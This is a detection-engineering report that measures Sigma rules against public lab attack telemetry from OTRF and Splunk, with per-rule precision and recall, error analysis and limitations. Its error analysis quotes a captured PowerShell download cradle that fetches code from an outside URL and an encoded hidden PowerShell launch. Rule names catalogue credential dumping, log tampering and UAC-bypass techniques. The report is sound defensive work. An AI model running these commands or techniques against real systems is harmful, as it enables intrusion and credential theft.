# Real Public Telemetry Validation Report

**Date:** 2026-12-30  
**Engine:** `02-python-ioc-analyzer/sigma_engine.py` (`pysigma`)  
**Evaluation script:** `tools/real_telemetry_eval.py` (persisted output: `web/data/real-telemetry-validation.json`)  
**Normalizer:** `tools/telemetry_normalizer.py`  

## Executive Summary

Prior to this update, all Sigma benchmarks in `soc-home-lab` ran exclusively on small synthetic log fixtures, with 20/103 KEV verified pairs (14 CVE-specific Sigma rules + 6 Python detectors) and only 1 Windows Sysmon Sigma rule. To address the synthetic-only and small-rule-set weaknesses, we validated existing applicable Sigma rules and expanded the rule library against **27 real public attack telemetry captures** from two widely used open-source datasets:

| Metric | Before | After |
|---|---:|---:|
| Public real-telemetry datasets integrated | 0 | **27** (16 OTRF + 11 Splunk) |
| Sigma rules validated with real TP on public telemetry | 0 | **27** (3 existing + 24 new) |
| Total verified detection + test pairs across repo | 20 (KEV synthetic) | **44** (20 KEV + 24 real-telemetry) |
| MITRE ATT&CK techniques validated on real telemetry | 3 | **28** |
| Real Windows Sysmon benign background events tested | 0 | **1,000** (EID 1: 450, EID 13: 300, EID 10: 250) |
| AWS CloudTrail benign baseline events tested | 0 | **2,829** (synthetic-noisy baseline) |
| Pooled metrics across 27 validated rules | — | **TP=110, FN=5, FP=32** (Precision=0.7746, Recall=0.9565, F1=0.856) |
| New 24 real-telemetry rules only | — | **TP=87, FN=4, FP=0** (Precision=1.0000, Recall=0.9560, F1=0.9775) |

> **Scope honesty:** All captures come from **public lab/simulation environments** (OTRF Windows lab VMs, Atomic Red Team on Splunk Attack Range, AWS test accounts) — **not** enterprise production telemetry. CISA KEV matrix coverage remains **20/103** because these public Windows/AWS captures do not contain CVE-2026 web/appliance exploit traffic.

## Public Datasets, Licenses & Pinned Commit SHAs

| Repository | License | Pinned Commit SHA | Captures Used | Platform / Format |
|---|---|---|---|---|
| [OTRF/Security-Datasets](https://github.com/OTRF/Security-Datasets) | MIT | `d9d40ef123d2c87d5d3df28c96bcab4f0faccc87` | 16 atomic Windows captures | Windows Sysmon / Security NDJSON |
| [splunk/attack_data](https://github.com/splunk/attack_data) | Apache-2.0 | `5950536c6392deaf5332da997ce41c48f4ac4e05` | 7 Windows + 4 AWS captures | Windows Sysmon XML & AWS CloudTrail JSON |

Committed offline subset (`data/real-telemetry/`, ~1.5 MB total) preserves verbatim normalized events with full provenance (`_sample_id`, `_source_repo`, `_source_commit`, `_source_file`, `_technique`, `_label`) so CI and `scripts/reproduce.sh` run deterministically without network access.

### Dataset Inventory

| Dataset ID | Source | Technique | Platform | Raw Events (EID 1/10/13 or total) | Attack Slice |
|---|---|---|---|---:|---:|
| `T1059.005_empire_launcher_vbs` | [OTRF/Security-Datasets](https://github.com/OTRF/Security-Datasets/blob/d9d40ef123d2c87d5d3df28c96bcab4f0faccc87/datasets/atomic/windows/execution/host/empire_launcher_vbs.zip) (MIT) | `T1059.005` | `windows_sysmon` | 392 | 2 |
| `T1218.005_mshta_vbscript_psh` | [OTRF/Security-Datasets](https://github.com/OTRF/Security-Datasets/blob/d9d40ef123d2c87d5d3df28c96bcab4f0faccc87/datasets/atomic/windows/defense_evasion/host/cmd_mshta_vbscript_execute_psh.zip) (MIT) | `T1218.005` | `windows_sysmon` | 235 | 2 |
| `T1197_bitsadmin_download` | [OTRF/Security-Datasets](https://github.com/OTRF/Security-Datasets/blob/d9d40ef123d2c87d5d3df28c96bcab4f0faccc87/datasets/atomic/windows/defense_evasion/host/cmd_bitsadmin_download_psh_script.zip) (MIT) | `T1197` | `windows_sysmon` | 113 | 1 |
| `T1562.002_wevtutil_eventlog` | [OTRF/Security-Datasets](https://github.com/OTRF/Security-Datasets/blob/d9d40ef123d2c87d5d3df28c96bcab4f0faccc87/datasets/atomic/windows/defense_evasion/host/cmd_wevtutil_modify_security_eventlog_path.zip) (MIT) | `T1562.002` | `windows_sysmon` | 16,477 | 2 |
| `T1562.002_auditpol_mod` | [OTRF/Security-Datasets](https://github.com/OTRF/Security-Datasets/blob/d9d40ef123d2c87d5d3df28c96bcab4f0faccc87/datasets/atomic/windows/defense_evasion/host/auditpol_system_user_auditpolicy_modification.zip) (MIT) | `T1562.002` | `windows_sysmon` | 11,652 | 5 |
| `T1562.004_netsh_fw_open` | [OTRF/Security-Datasets](https://github.com/OTRF/Security-Datasets/blob/d9d40ef123d2c87d5d3df28c96bcab4f0faccc87/datasets/atomic/windows/defense_evasion/host/cmd_netsh_fw_mod_open_ports.zip) (MIT) | `T1562.004` | `windows_sysmon` | 371 | 2 |
| `T1218.004_installutil` | [OTRF/Security-Datasets](https://github.com/OTRF/Security-Datasets/blob/d9d40ef123d2c87d5d3df28c96bcab4f0faccc87/datasets/atomic/windows/defense_evasion/host/covenant_installutil.zip) (MIT) | `T1218.004` | `windows_sysmon` | 860 | 1 |
| `T1003.003_ntdsutil_dump` | [OTRF/Security-Datasets](https://github.com/OTRF/Security-Datasets/blob/d9d40ef123d2c87d5d3df28c96bcab4f0faccc87/datasets/atomic/windows/credential_access/host/cmd_dumping_ntds_dit_file_ntdsutil.zip) (MIT) | `T1003.003` | `windows_sysmon` | 7,843 | 1 |
| `T1003.002_esentutl_sam` | [OTRF/Security-Datasets](https://github.com/OTRF/Security-Datasets/blob/d9d40ef123d2c87d5d3df28c96bcab4f0faccc87/datasets/atomic/windows/credential_access/host/cmd_sam_copy_esentutl.zip) (MIT) | `T1003.002` | `windows_sysmon` | 454 | 1 |
| `T1003.001_mimikatz_logonpw` | [OTRF/Security-Datasets](https://github.com/OTRF/Security-Datasets/blob/d9d40ef123d2c87d5d3df28c96bcab4f0faccc87/datasets/atomic/windows/credential_access/host/empire_mimikatz_logonpasswords.zip) (MIT) | `T1003.001` | `windows_sysmon` | 318 | 1 |
| `T1053.005_schtasks_std` | [OTRF/Security-Datasets](https://github.com/OTRF/Security-Datasets/blob/d9d40ef123d2c87d5d3df28c96bcab4f0faccc87/datasets/atomic/windows/persistence/host/empire_schtasks_creation_standard_user.zip) (MIT) | `T1053.005` | `windows_sysmon` | 609 | 1 |
| `T1547.001_reg_run_key` | [OTRF/Security-Datasets](https://github.com/OTRF/Security-Datasets/blob/d9d40ef123d2c87d5d3df28c96bcab4f0faccc87/datasets/atomic/windows/persistence/host/empire_persistence_registry_modification_run_keys_standard_user.zip) (MIT) | `T1547.001` | `windows_sysmon` | 7,427 | 1 |
| `T1505.003_proxylogon_rce` | [OTRF/Security-Datasets](https://github.com/OTRF/Security-Datasets/blob/d9d40ef123d2c87d5d3df28c96bcab4f0faccc87/datasets/atomic/windows/persistence/host/proxylogon_ssrf_rce_poc.zip) (MIT) | `T1505.003` | `windows_sysmon` | 3,676 | 2 |
| `T1069.001_net_localgroup` | [OTRF/Security-Datasets](https://github.com/OTRF/Security-Datasets/blob/d9d40ef123d2c87d5d3df28c96bcab4f0faccc87/datasets/atomic/windows/discovery/host/empire_shell_net_localgroup_administrators.zip) (MIT) | `T1069.001` | `windows_sysmon` | 415 | 2 |
| `T1087.001_net_local_users` | [OTRF/Security-Datasets](https://github.com/OTRF/Security-Datasets/blob/d9d40ef123d2c87d5d3df28c96bcab4f0faccc87/datasets/atomic/windows/discovery/host/empire_shell_net_local_users.zip) (MIT) | `T1087.001` | `windows_sysmon` | 864 | 2 |
| `T1548.002_uac_fodhelper` | [OTRF/Security-Datasets](https://github.com/OTRF/Security-Datasets/blob/d9d40ef123d2c87d5d3df28c96bcab4f0faccc87/datasets/atomic/windows/privilege_escalation/host/empire_uac_shellapi_fodhelper.zip) (MIT) | `T1548.002` | `windows_sysmon` | 1,112 | 2 |
| `T1059.001_encoded_powershell_sysmon` | [splunk/attack_data](https://github.com/splunk/attack_data/blob/5950536c6392deaf5332da997ce41c48f4ac4e05/datasets/attack_techniques/T1059.001/encoded_powershell/windows-sysmon.log) (Apache-2.0) | `T1059.001` | `windows_sysmon` | 1,130 | 1 |
| `T1059.001_hidden_powershell_sysmon` | [splunk/attack_data](https://github.com/splunk/attack_data/blob/5950536c6392deaf5332da997ce41c48f4ac4e05/datasets/attack_techniques/T1059.001/hidden_powershell/windows-sysmon.log) (Apache-2.0) | `T1059.001` | `windows_sysmon` | 16,972 | 12 |
| `T1218.010_regsvr32_sysmon` | [splunk/attack_data](https://github.com/splunk/attack_data/blob/5950536c6392deaf5332da997ce41c48f4ac4e05/datasets/attack_techniques/T1218.010/atomic_red_team/windows-sysmon.log) (Apache-2.0) | `T1218.010` | `windows_sysmon` | 3,280 | 7 |
| `T1218.011_rundll32_sysmon` | [splunk/attack_data](https://github.com/splunk/attack_data/blob/5950536c6392deaf5332da997ce41c48f4ac4e05/datasets/attack_techniques/T1218.011/atomic_red_team/windows-sysmon.log) (Apache-2.0) | `T1218.011` | `windows_sysmon` | 11,999 | 4 |
| `T1490_shadowcopy_del_sysmon` | [splunk/attack_data](https://github.com/splunk/attack_data/blob/5950536c6392deaf5332da997ce41c48f4ac4e05/datasets/attack_techniques/T1490/shadowcopy_del/wmicshadowcopydelete_sysmon.log) (Apache-2.0) | `T1490` | `windows_sysmon` | 1 | 1 |
| `T1562.001_defender_exclusion_sysmon` | [splunk/attack_data](https://github.com/splunk/attack_data/blob/5950536c6392deaf5332da997ce41c48f4ac4e05/datasets/attack_techniques/T1562.001/defender_exclusion_sysmon/sysmon.log) (Apache-2.0) | `T1562.001` | `windows_sysmon` | 3,749 | 5 |
| `T1047_wmic_sysmon` | [splunk/attack_data](https://github.com/splunk/attack_data/blob/5950536c6392deaf5332da997ce41c48f4ac4e05/datasets/attack_techniques/T1047/atomic_red_team/windows-sysmon.log) (Apache-2.0) | `T1047` | `windows_sysmon` | 6,085 | 4 |
| `T1078.004_aws_login_sfa_cloudtrail` | [splunk/attack_data](https://github.com/splunk/attack_data/blob/5950536c6392deaf5332da997ce41c48f4ac4e05/datasets/attack_techniques/T1078.004/aws_login_sfa/cloudtrail.json) (Apache-2.0) | `T1078.004` | `aws_cloudtrail` | 2 | 2 |
| `T1110.001_aws_login_failure_cloudtrail` | [splunk/attack_data](https://github.com/splunk/attack_data/blob/5950536c6392deaf5332da997ce41c48f4ac4e05/datasets/attack_techniques/T1110.001/aws_login_failure/aws_cloudtrail_events.json) (Apache-2.0) | `T1110.001` | `aws_cloudtrail` | 7 | 7 |
| `T1562.008_aws_delete_sec_cloudtrail` | [splunk/attack_data](https://github.com/splunk/attack_data/blob/5950536c6392deaf5332da997ce41c48f4ac4e05/datasets/attack_techniques/T1562.008/aws_delete_security_services/aws_cloudtrail_events.json) (Apache-2.0) | `T1562.008` | `aws_cloudtrail` | 8 | 8 |
| `T1098_aws_iam_delete_policy_cloudtrail` | [splunk/attack_data](https://github.com/splunk/attack_data/blob/5950536c6392deaf5332da997ce41c48f4ac4e05/datasets/attack_techniques/T1098/aws_iam_delete_policy/aws_iam_delete_policy.json) (Apache-2.0) | `T1098` | `aws_cloudtrail` | 116 | 20 |

## Log Normalization & Field Mapping (`tools/telemetry_normalizer.py`)

No field values are fabricated or rewritten. The normalizer maps source schemas into the flat/nested dict shape expected by `02-python-ioc-analyzer/sigma_engine.py`:

| Source Format | Source Field / Path | Normalized Sigma Field | Notes |
|---|---|---|---|
| OTRF Mordor NDJSON | `EventID` / `event_id` | `EventID` (`int`) | Filtered to Sysmon channel for Windows rules |
| OTRF Mordor NDJSON | `Image`, `CommandLine`, `ParentImage`, `TargetObject`, `Details`, `SourceImage`, `TargetImage`, `GrantedAccess` | Same canonical Sysmon names | Preserved verbatim |
| Splunk Sysmon XML | `<System><EventID>`, `<Channel>`, `<Provider Name>` | `EventID` (`int`), `Channel`, `Provider_Name` | Parsed via stdlib `xml.etree.ElementTree` |
| Splunk Sysmon XML | `<EventData><Data Name='...'>` | Canonical Sysmon field names | Preserved verbatim |
| Splunk CloudTrail JSON | `eventName`, `eventSource`, `userAgent`, `responseElements.ConsoleLogin`, `additionalEventData.MFAUsed` | Nested JSON preserved | `sigma_engine.py` resolves dot-notation natively |

## Per-Rule Validation Results

### Existing Repository Sigma Rules (6 evaluated on Windows/CloudTrail telemetry)

| Rule | Platform | Technique(s) | TP / Target | FN | FP / Benign | Precision | Recall | F1 | Notes |
|---|---|---|---:|---:|---:|---:|---:|---:|---|
| `sigma_suspicious_encoded_command` | `windows_sysmon` | T1059.001 | 14/15 | 1 | 1/1000 | 0.9333 | 0.9333 | 0.9333 |  |
| `sigma_aws_console_login_failure` | `aws_cloudtrail` | T1110.001 | 7/7 | 0 | 31/2829 | 0.1842 | 1.0000 | 0.3111 |  |
| `sigma_console_login_without_mfa` | `aws_cloudtrail` | T1078.004 | 2/2 | 0 | 0/2829 | 1.0000 | 1.0000 | 1.0000 |  |
| `sigma_cloudtrail_logging_disabled` | `aws_cloudtrail` | T1562.008 | 0/0 | 0 | 0/2829 | — | — | — | No StopLogging/DeleteTrail capture in current public slice; evaluated on benign baseline + CloudTrail attack slices. |
| `sigma_console_login_scripted_user_agent` | `aws_cloudtrail` | T1078.004 | 0/0 | 0 | 0/2829 | — | — | — | Public ConsoleLogin captures used browser user-agents; evaluated on benign baseline + CloudTrail attack slices. |
| `sigma_failed_root_console_login` | `aws_cloudtrail` | T1078.004 | 0/0 | 0 | 0/2829 | — | — | — | Public failed login capture targeted IAMUser rather than Root; evaluated on benign baseline + CloudTrail attack slices. |

### New Real-Telemetry-Grounded Sigma Rules (`detections/real-telemetry-sigma/`, 24 rules)

| Rule | Platform | Technique(s) | TP / Target | FN | FP / Benign | Precision | Recall | F1 |
|---|---|---|---:|---:|---:|---:|---:|---:|
| `win_wscript_spawns_powershell` | `windows_sysmon` | T1059.001, T1059.005 | 1/2 | 1 | 0/1000 | 1.0000 | 0.5000 | 0.6667 |
| `win_powershell_hidden_unrestricted` | `windows_sysmon` | T1059.001 | 13/14 | 1 | 0/1000 | 1.0000 | 0.9286 | 0.9630 |
| `win_mshta_script_execution` | `windows_sysmon` | T1218.005 | 2/2 | 0 | 0/1000 | 1.0000 | 1.0000 | 1.0000 |
| `win_bitsadmin_file_transfer` | `windows_sysmon` | T1105, T1197 | 1/1 | 0 | 0/1000 | 1.0000 | 1.0000 | 1.0000 |
| `win_wevtutil_log_tampering` | `windows_sysmon` | T1070.001, T1562.002 | 2/2 | 0 | 0/1000 | 1.0000 | 1.0000 | 1.0000 |
| `win_auditpol_disable_policy` | `windows_sysmon` | T1562.002 | 5/5 | 0 | 0/1000 | 1.0000 | 1.0000 | 1.0000 |
| `win_netsh_firewall_rule_change` | `windows_sysmon` | T1562.004 | 2/2 | 0 | 0/1000 | 1.0000 | 1.0000 | 1.0000 |
| `win_installutil_applocker_bypass` | `windows_sysmon` | T1218.004 | 1/1 | 0 | 0/1000 | 1.0000 | 1.0000 | 1.0000 |
| `win_ntdsutil_ifm_ad_dump` | `windows_sysmon` | T1003.003 | 1/1 | 0 | 0/1000 | 1.0000 | 1.0000 | 1.0000 |
| `win_esentutl_vss_sam_copy` | `windows_sysmon` | T1003.002 | 1/1 | 0 | 0/1000 | 1.0000 | 1.0000 | 1.0000 |
| `win_lsass_suspicious_process_access` | `windows_sysmon` | T1003.001 | 1/1 | 0 | 0/1000 | 1.0000 | 1.0000 | 1.0000 |
| `win_schtasks_create_powershell` | `windows_sysmon` | T1053.005 | 1/1 | 0 | 0/1000 | 1.0000 | 1.0000 | 1.0000 |
| `win_registry_run_key_persistence` | `windows_sysmon` | T1547.001 | 1/1 | 0 | 0/1000 | 1.0000 | 1.0000 | 1.0000 |
| `win_iis_w3wp_spawns_shell` | `windows_sysmon` | T1190, T1505.003 | 2/2 | 0 | 0/1000 | 1.0000 | 1.0000 | 1.0000 |
| `win_net_localgroup_admin_enum` | `windows_sysmon` | T1069.001 | 2/2 | 0 | 0/1000 | 1.0000 | 1.0000 | 1.0000 |
| `win_net_user_enum_from_shell` | `windows_sysmon` | T1087.001 | 2/2 | 0 | 0/1000 | 1.0000 | 1.0000 | 1.0000 |
| `win_uac_bypass_ms_settings_hijack` | `windows_sysmon` | T1548.002 | 2/2 | 0 | 0/1000 | 1.0000 | 1.0000 | 1.0000 |
| `win_wmic_shadowcopy_delete` | `windows_sysmon` | T1490 | 1/1 | 0 | 0/1000 | 1.0000 | 1.0000 | 1.0000 |
| `win_regsvr32_squiblydoo_remote` | `windows_sysmon` | T1218.010 | 5/7 | 2 | 0/1000 | 1.0000 | 0.7143 | 0.8333 |
| `win_rundll32_script_proxy_exec` | `windows_sysmon` | T1218.011 | 4/4 | 0 | 0/1000 | 1.0000 | 1.0000 | 1.0000 |
| `win_defender_exclusion_tampering` | `windows_sysmon` | T1562.001 | 5/5 | 0 | 0/1000 | 1.0000 | 1.0000 | 1.0000 |
| `win_wmic_recon_enumeration` | `windows_sysmon` | T1047 | 4/4 | 0 | 0/1000 | 1.0000 | 1.0000 | 1.0000 |
| `aws_security_service_deletion` | `aws_cloudtrail` | T1562.008 | 8/8 | 0 | 0/2829 | 1.0000 | 1.0000 | 1.0000 |
| `aws_iam_policy_deletion` | `aws_cloudtrail` | T1098 | 20/20 | 0 | 0/2829 | 1.0000 | 1.0000 | 1.0000 |

### Non-Applicable Existing Rules (Not Fabricated)

14 CVE-specific KEV webserver/Linux Sigma rules (07-kev-hunting/detect/), 2 Node-RED rules, 1 TLV parser rule, and 5 CloudTrail SIEM rules were not matched against these Windows Sysmon / AWS CloudTrail datasets because no matching CVE-2026 or Node-RED public captures exist in OTRF/Security-Datasets or splunk/attack_data.

## Error Analysis (Every FP and FN Accounted For)

1. **`sigma_aws_console_login_failure` — 31 FP / 2,829 benign CloudTrail events (F1 = 0.3111):** Single-event failed login rules cannot distinguish brute-force attacks from ordinary employee password typos (e.g., shared office NAT mistypes in `sample_cloudtrail_noisy.json`). Production deployment requires temporal aggregation (e.g., `count() >= 5 by sourceIPAddress` over 10m), which is outside `sigma_engine.py`'s stateless single-event matcher.
2. **`win_regsvr32_squiblydoo_remote` — 2 FN / 7 real attack events (`splunk:T1218.010_regsvr32_sysmon:E1705`, `E2640`):** In the Atomic Red Team capture, two tests renamed `regsvr32.exe` to `C:\Temp\notregsvr32.exe` (T1036.003 Masquerading). Matching `Image|endswith: '\regsvr32.exe'` misses renamed binaries; detecting masqueraded LOLBins requires matching Sysmon `OriginalFileName: 'REGSVR32.EXE'` or `scrobj.dll` command-line patterns regardless of binary name.
3. **`sigma_suspicious_encoded_command` — 1 FP / 1,000 Windows benign baseline events (`splunk:T1059.001_hidden_powershell_sysmon:E16893`):** Auditing this alert revealed **benign-pool label contamination**: `E16893` is an Atomic Red Team PowerShell download cradle (`(New-Object Net.WebClient).DownloadFile('http://bit.ly/L3g1tCrad1e', ...)`) from the same capture that slipped past the automated keyword-exclusion filter when constructing the background pool. We report it transparently as-is rather than hiding it.
4. **`win_wscript_spawns_powershell`, `win_powershell_hidden_unrestricted`, and `sigma_suspicious_encoded_command` — 1 FN each on `otrf:T1059.005_empire_launcher_vbs:L73`:** The 2-event slice contains both the parent launch (`explorer.exe -> wscript.exe launcher.vbs`, L73) and the child PowerShell payload (`wscript.exe -> powershell.exe -noP -sta -w 1 -enc ...`). Each rule fires on the PowerShell stage and not on the bare `wscript.exe launcher.vbs` launch.
5. **Benign look-alikes observed in real Windows background telemetry:** During rule design, real background captures contained `MsMpEng.exe` writing to `HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run\WindowsDefender` (OTRF `T1547.001`) and `amazon-ssm-agent.exe` executing `wmic OS get Version /format:list` (Splunk `T1047`). Scoping `win_registry_run_key_persistence` to script/shell writers and `win_wmic_recon_enumeration` to high-signal WMIC subcommands avoided false positives on both legitimate host services.

## Limitations

- **Lab telemetry, not enterprise production telemetry:** OTRF Security-Datasets and Splunk `attack_data` are captured on Windows lab VMs and AWS test accounts running Atomic Red Team / Empire / Covenant simulations. Enterprise endpoints have far richer background software diversity, so 0 FP on 1,000 lab background events is **not** a production false-positive rate.
- **OS & sensor scope:** Validated on Windows Sysmon (EventIDs 1, 10, 13) and AWS CloudTrail JSON only. Linux auditd/eBPF, macOS EndpointSecurity, and real enterprise webserver/proxy logs are not covered in this suite.
- **Selection bias & small attack slices:** Each attack slice contains 1–20 verbatim events from the selected captures (62 Windows attack events + 37 CloudTrail attack events total). New rules were written with knowledge of the public technique families (in-distribution validation), though tested against 1,000 unseen background Sysmon events.
- **CloudTrail benign baseline:** Because `splunk/attack_data` CloudTrail captures contain attack events only, CloudTrail FP counts use the repository's existing synthetic-noisy benign records (`sample_cloudtrail_noisy.json`, 2,829 benign events).
- **Stateless matching:** `sigma_engine.py` evaluates one record at a time and does not support Sigma temporal aggregation (`count() by`, `near`).

## Reproduce

```bash
python3 tools/real_telemetry_eval.py --check
python3 -m pytest -q tools/tests/test_real_telemetry.py
```
